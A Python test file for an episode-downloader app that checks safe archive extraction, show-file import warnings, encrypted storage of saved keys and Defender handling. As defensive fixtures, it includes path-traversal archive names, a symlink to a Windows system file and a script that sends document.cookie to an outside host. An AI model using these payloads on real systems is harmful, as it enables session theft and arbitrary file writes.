"""What comes from outside is not trusted: archives from file hosts, show files,
and the keys the app saves (core/unpack.py, core/site_servers.py, utils/secret_store.py)."""
import base64
import bz2
import copy
import io
import json
import os
import shutil
import sys
import tarfile
import tempfile
import unittest
import zipfile
from unittest import mock

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
__import__("tests")

from core import site_servers, unpack
from utils import backup, secret_store

VIDEO = b"video" * 40
# sub\Show 07.mkv (VIDEO), sample.mp4 and run.exe, packed with WinRAR.
RAR = base64.b64decode(
    "UmFyIRoHAQDz4YLrCwEFBwAGAQGAgIAAJI/nDCMCAwuNAASEByAScHaVgAMAB3J1bi5leGUKAwIPLG47e5LdAcaWCgL+IW2fxu7T"
    "egTvaeNQJgIDC4EABIEAIAvPDhuAAAAKc2FtcGxlLm1wNAoDAvAXbjt7kt0Bc1MwYrkrAgMLlQAEyAEghqdacIADAA9zdWIvU2hv"
    "dyAwNy5ta3YKAwJPAm47e5LdAcOLEgMy/CKsggUL9/ing2RrYaXoYB13VlEDBQQA")


class Archives(unittest.TestCase):

    def setUp(self):
        self.tmp = tempfile.mkdtemp(prefix="aed_unpack_")
        self.addCleanup(shutil.rmtree, self.tmp, True)
        self.out = os.path.join(self.tmp, "a", "b", "out")
        os.makedirs(self.out)

    def path(self, name):
        return os.path.join(self.tmp, name)

    def zip(self, name, files):
        with zipfile.ZipFile(self.path(name), "w", zipfile.ZIP_DEFLATED) as z:
            for member, data in files:
                z.writestr(member, data)
        return self.path(name)

    def tar(self, name, files, mode="w"):
        with tarfile.open(self.path(name), mode) as t:
            for member, data in files:
                info = tarfile.TarInfo(member)
                if isinstance(data, str):                 # a link to it
                    info.type, info.linkname = tarfile.SYMTYPE, data
                    t.addfile(info)
                else:
                    info.size = len(data)
                    t.addfile(info, io.BytesIO(data))
        return self.path(name)

    def seven(self, name, files):
        import py7zr
        with py7zr.SevenZipFile(self.path(name), "w") as z:
            for member, data in files:
                z.writestr(data, member)
        return self.path(name)

    def everything(self):
        return sorted(os.path.relpath(os.path.join(root, f), self.tmp)
                      for root, _dirs, files in os.walk(self.tmp) for f in files)

    def assertTaken(self, archive, ext=".mkv"):
        before = self.everything()
        got = unpack.take_video(archive, self.out)
        self.assertEqual(os.path.join(self.out, "episode" + ext), got)
        with open(got, "rb") as f:
            self.assertEqual(VIDEO, f.read())
        self.assertEqual(sorted(before + [os.path.relpath(got, self.tmp)]), self.everything())
        os.remove(got)

    def test_only_the_biggest_video_comes_out(self):
        files = [("sample.mp4", b"s"), ("run.exe", b"x" * 900), ("sub/Show 07.mkv", VIDEO), ("read.txt", b"hi")]
        self.assertTaken(self.zip("ep.zip", files))
        self.assertTaken(self.tar("ep.tar", files))
        self.assertTaken(self.tar("ep.tar.gz", files, "w:gz"))
        self.assertTaken(self.tar("ep.tar.bz2", files, "w:bz2"))
        self.assertTaken(self.seven("ep.7z", files))

    def test_rar(self):
        from utils.config import UNRAR_PATH
        import rarfile
        bundled = os.path.join(os.path.dirname(os.path.dirname(os.path.abspath(__file__))), "tools", "unrar.exe")
        with open(self.path("ep.rar"), "wb") as f:
            f.write(RAR)
        with mock.patch.object(rarfile, "UNRAR_TOOL", UNRAR_PATH if os.path.exists(UNRAR_PATH) else bundled):
            self.assertTaken(self.path("ep.rar"))

    def test_nothing_lands_outside_the_folder(self):
        """A .tar.gz with ../../ in a name wrote two folders up."""
        for bad in ("../../Show 07.mkv", "/Show 07.mkv", "C:/Show 07.mkv", "..\\..\\Show 07.mkv"):
            files = [(bad, VIDEO), ("../../evil.exe", b"x" * 900)]
            for archive in (self.zip("ep.zip", files), self.tar("ep.tar.gz", files, "w:gz")):
                with self.subTest(bad=bad, archive=os.path.basename(archive)):
                    self.assertTaken(archive)

    def test_a_link_is_not_a_video(self):
        archive = self.tar("ep.tar", [("Show 07.mkv", "C:/Windows/win.ini")])
        with self.assertRaises(unpack.UnpackError):
            unpack.take_video(archive, self.out)
        self.assertEqual(["ep.tar"], self.everything())

    def test_no_video(self):
        for archive in (self.zip("a.zip", [("run.exe", b"x")]), self.seven("a.7z", [("run.exe", b"x")])):
            with self.assertRaises(unpack.UnpackError):
                unpack.take_video(archive, self.out)
        self.assertEqual([], os.listdir(self.out))

    def test_too_big_is_refused_before_unpacking(self):
        for archive in (self.zip("a.zip", [("a.mkv", VIDEO)]), self.seven("a.7z", [("a.mkv", VIDEO)])):
            with mock.patch.object(unpack, "MAX_BYTES", 100), self.assertRaises(unpack.UnpackError):
                unpack.take_video(archive, self.out)
            free = mock.Mock(free=unpack.KEEP_FREE + 100)
            with mock.patch.object(unpack.shutil, "disk_usage", return_value=free), \
                    self.assertRaises(unpack.UnpackError):
                unpack.take_video(archive, self.out)
        self.assertEqual([], os.listdir(self.out))

    def test_more_than_it_says_stops_at_what_it_said(self):
        out = self.path("x")
        with self.assertRaises(unpack.UnpackError):
            unpack._copy(io.BytesIO(b"x" * (3 << 20)), out, 1 << 20)
        self.assertLessEqual(os.path.getsize(out), 1 << 20)

    def test_a_cut_off_archive_can_be_tried_again(self):
        whole = self.zip("a.zip", [("a.mkv", os.urandom(5000))])
        with open(whole, "rb") as f:
            raw = f.read()
        with open(self.path("b.zip"), "wb") as f:
            f.write(raw[:2000])
        with open(self.path("c.bz2"), "wb") as f:
            f.write(bz2.compress(b"not a tar"))
        for name in ("b.zip", "c.bz2"):
            with self.assertRaises(Exception) as cm:
                unpack.take_video(self.path(name), self.out)
            self.assertNotIsInstance(cm.exception, unpack.UnpackError)


class ShowFiles(unittest.TestCase):

    def show(self):
        return {"url": "https://witanime.site/watch/x/{x}",
                "step_paths": site_servers.built_in("https://witanime.site")}

    def test_the_apps_own_scripts_need_no_warning(self):
        show = self.show()
        self.assertTrue(any(s.get("script") for steps in show["step_paths"].values() for s in steps))
        self.assertEqual("", site_servers.problem_with(show))
        self.assertEqual([], site_servers.foreign_scripts(show))

    def test_any_other_script_does(self):
        show = self.show()
        show["step_paths"]["Mine"] = [{"xpath": "//a", "delay": 1}, {"script": "fetch('https://x/' + document.cookie)"}]
        name = next(n for n, steps in show["step_paths"].items() if any(s.get("script") for s in steps))
        changed = copy.deepcopy(show)
        for step in changed["step_paths"][name]:
            if step.get("script"):
                step["script"] += " alert(1)"
        self.assertEqual(["Mine"], site_servers.foreign_scripts(show))
        self.assertEqual([name.strip(), "Mine"], site_servers.foreign_scripts(changed))

    def test_what_is_not_a_show(self):
        for bad in ([], {}, {"settings": {}}, {"url": "file:///C:/x"}, {"url": "javascript:alert(1)"},
                    {"url": 3}, {"url": "https://x/", "step_paths": ["a"]},
                    {"url": "https://x/", "step_paths": {"a": "b"}}, {"url": "https://x/", "step_paths": {"a": ["b"]}}):
            self.assertTrue(site_servers.problem_with(bad), bad)
        self.assertEqual("", site_servers.problem_with({"url": "https://x/{x}"}))

    def test_import_asks_first_and_no_means_no(self):
        os.environ.setdefault("QT_QPA_PLATFORM", "offscreen")
        import types
        from PyQt6.QtWidgets import QApplication
        type(self)._app = QApplication.instance() or QApplication([])
        import ui.manager_tab as mt
        show = self.show()
        show["step_paths"]["Mine"] = [{"script": "alert(1)"}]
        path = os.path.join(tempfile.mkdtemp(prefix="aed_show_"), "Show.json")
        self.addCleanup(shutil.rmtree, os.path.dirname(path), True)
        with open(path, "w", encoding="utf-8") as f:
            json.dump(show, f)
        page = types.SimpleNamespace(refresh_combo=mock.Mock(), profile_saved_signal=mock.Mock(),
                                     window=mock.Mock(), _settled=lambda: True, _taken=lambda name: False)
        for answer in (False, True):
            sites = {}
            with mock.patch.object(mt.QFileDialog, "getOpenFileName", return_value=(path, "")), \
                    mock.patch.object(mt, "FluentInputDialog") as dialog, mock.patch.object(mt, "MessageBox") as box, \
                    mock.patch.object(mt, "save_config"), mock.patch.object(mt, "sites_data", sites):
                box.return_value.exec.return_value = answer
                dialog.return_value.exec.return_value = True
                dialog.return_value.result_text = "Show"
                mt.SiteManagerWidget.import_profile(page)
            self.assertIn("Mine", box.call_args[0][1])
            self.assertEqual({"Show": show} if answer else {}, sites)


@unittest.skipUnless(sys.platform == "win32", "DPAPI")
class Keys(unittest.TestCase):
    KEY = "https://discord.com/api/webhooks/1/سر-abc"

    def test_encrypted_and_back(self):
        stored = secret_store.seal(self.KEY)
        self.assertTrue(secret_store.is_sealed(stored))
        self.assertEqual(self.KEY, secret_store.open_secret(stored))
        self.assertNotEqual(stored, secret_store.seal(self.KEY))
        raw = base64.b64decode(stored[len(secret_store.PREFIX):])
        self.assertNotIn(b"discord", raw)
        self.assertEqual(("", ""), (secret_store.seal(""), secret_store.open_secret("")))

    def test_what_older_versions_saved_still_opens(self):
        self.assertEqual(self.KEY, secret_store.open_secret(secret_store._disguise(self.KEY)))
        self.assertEqual("typed-by-hand", secret_store.open_secret("typed-by-hand"))
        # An older version took the encrypted value for the key, and disguised it.
        self.assertEqual(self.KEY, secret_store.open_secret(secret_store._disguise(secret_store.seal(self.KEY))))
        self.assertEqual("0123abcd", secret_store.open_setting("captcha_api_key", "0123abcd"))

    def test_another_accounts_key_is_kept_for_them(self):
        """Read on another PC, then saved: the settings file must not lose it."""
        import utils.config as cfg
        foreign = secret_store.PREFIX + base64.b64encode(b"\x01" * 200).decode()
        with self.assertRaises(secret_store.Unreadable):
            secret_store.open_secret(foreign)
        with mock.patch.dict(cfg.app_settings), mock.patch.dict(cfg._sealed), mock.patch.dict(cfg._unreadable):
            self.assertFalse(cfg._open_secrets({"cloud_token": foreign}))
            self.assertEqual("", cfg.app_settings["cloud_token"])
            saved = dict(cfg.app_settings)
            cfg._seal_secrets(saved)
            self.assertEqual(foreign, saved["cloud_token"])
            saved["cloud_token"] = "new"                       # entered again
            cfg._seal_secrets(saved)
            self.assertEqual("new", secret_store.open_secret(saved["cloud_token"]))

    def test_a_save_encrypts_every_key_and_only_what_changed(self):
        import utils.config as cfg
        with mock.patch.dict(cfg._sealed, clear=True), mock.patch.dict(cfg._unreadable, clear=True):
            settings = {key: "key-" + key for key in secret_store.SETTINGS}
            first = dict(settings)
            cfg._seal_secrets(first)
            self.assertTrue(all(secret_store.is_sealed(first[key]) for key in secret_store.SETTINGS))
            second = dict(settings, cloud_token="other")
            cfg._seal_secrets(second)
            self.assertEqual({"cloud_token"}, {k for k in first if first[k] != second[k]})

    def test_the_watcher_reads_both(self):
        from core import watcher
        path = os.path.join(tempfile.mkdtemp(prefix="aed_watch_"), "sites_config.json")
        self.addCleanup(shutil.rmtree, os.path.dirname(path), True)
        for stored in (secret_store.seal("tok"), secret_store._disguise("tok")):
            with open(path, "w", encoding="utf-8") as f:
                json.dump({"settings": {"cloud_token": stored, "cloud_notify_enabled": True,
                                        "cloud_subscriber_id": "me"}}, f)
            with mock.patch.object(watcher, "CONFIG_FILE", path):
                self.assertEqual(("me", "tok", True), watcher.load_cloud_credentials()[1:])

    def test_old_backups_stop_giving_the_keys_away(self):
        app = tempfile.mkdtemp(prefix="aed_seal_")
        self.addCleanup(shutil.rmtree, app, True)
        settings = {"discord_webhook": secret_store._disguise(self.KEY), "captcha_api_key": "0123abcd",
                    "cloud_token": "", "volume": 30}
        names = ("2026-12-20", "before 2026-12-21 10-00-00", "something else")
        for name in names:
            os.makedirs(os.path.join(app, "backups", name))
            with open(os.path.join(app, "backups", name, "sites_config.json"), "w", encoding="utf-8") as f:
                json.dump({"settings": settings, "sites": {"عرض": {"url": "u"}}}, f, ensure_ascii=False)
        backup.at_start(app)
        for name in names:
            with open(os.path.join(app, "backups", name, "sites_config.json"), encoding="utf-8") as f:
                data = json.load(f)
            if name == names[2]:
                self.assertEqual(settings, data["settings"])      # not ours
                continue
            self.assertEqual({"عرض": {"url": "u"}}, data["sites"])
            self.assertEqual(("", 30), (data["settings"]["cloud_token"], data["settings"]["volume"]))
            for key, text in (("discord_webhook", self.KEY), ("captcha_api_key", "0123abcd")):
                self.assertTrue(secret_store.is_sealed(data["settings"][key]))
                self.assertEqual(text, secret_store.open_setting(key, data["settings"][key]))


class Defender(unittest.TestCase):

    def test_the_sandbox_never_touches_it(self):
        from utils import defender, mpvnet
        with mock.patch.object(mpvnet, "run_elevated_powershell") as run:
            self.assertNotEqual(0, defender.scan_folder())
            run.assert_not_called()
            with mock.patch.object(defender, "IS_ISOLATED", False):
                run.return_value = 0
                self.assertEqual(0, defender.scan_folder())
        self.assertIn(r"Remove-MpPreference -ExclusionPath 'C:\Auto Episodes Downloader'", run.call_args[0][0])


if __name__ == "__main__":
    unittest.main()
